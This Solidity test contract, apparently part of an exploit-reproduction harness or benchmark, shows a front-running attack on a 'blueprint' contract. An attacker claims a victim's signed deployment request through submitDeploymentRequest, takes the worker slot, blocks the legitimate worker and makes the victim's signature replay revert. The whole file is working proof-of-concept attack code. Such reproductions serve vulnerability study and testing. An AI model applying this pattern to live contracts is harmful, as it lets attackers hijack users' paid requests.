// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L06_r1 is ExhibitHarness {
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    address private signer;
    bytes32 private victimProject;
    bytes32 private victimRequest;
    bytes private victimSig;

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createVictimSignedRequest() private {
        uint256 pk = 0xA11CE;
        victimProject = keccak256("victimProject");

        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 digest = blueprint.getRequestDeploymentDigest(victimProject, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        victimSig = abi.encodePacked(r, s, v);

        address relayer = address(0xCAFE);
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(
            victimProject, PROPOSAL, address(0), SERVER, address(mockToken), victimSig
        );

        victimRequest = blueprint.getLatestDeploymentRequestID(signer);
    }

    function _createControlRequest() private returns (bytes32 projectIdControl, bytes32 requestIdControl) {
        address controlUser = address(0xB0B);
        projectIdControl = keccak256("controlProject");

        vm.prank(controlUser);
        blueprint.createProjectIDAndDeploymentRequest(projectIdControl, "controlProposal", SERVER);

        requestIdControl = blueprint.getLatestDeploymentRequestID(controlUser);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        signer = vm.addr(0xA11CE);
        address attacker = address(0xBAD);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayments();
        _createVictimSignedRequest();
        (bytes32 controlProject, bytes32 controlRequest) = _createControlRequest();

        address worker = address(0x1234);

        vm.prank(worker);
        bool okBefore = _probe(
            "workerAcceptsDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", controlProject, controlRequest)
        );
        assertTrue(okBefore, "control accept failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(victimProject, victimRequest);

        vm.prank(worker);
        bool okAfter = _probe(
            "workerAcceptsDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", victimProject, victimRequest)
        );
        assertFalse(okAfter, "victim request still acceptable");

        (, address deployWorker) = blueprint.requestDeploymentStatus(victimRequest);
        assertEq(deployWorker, attacker, "attacker not assigned");

        vm.prank(address(0xCAFE));
        vm.expectRevert();
        blueprint.createAgentWithTokenWithSig(
            victimProject, PROPOSAL, address(0), SERVER, address(mockToken), victimSig
        );
    }
}
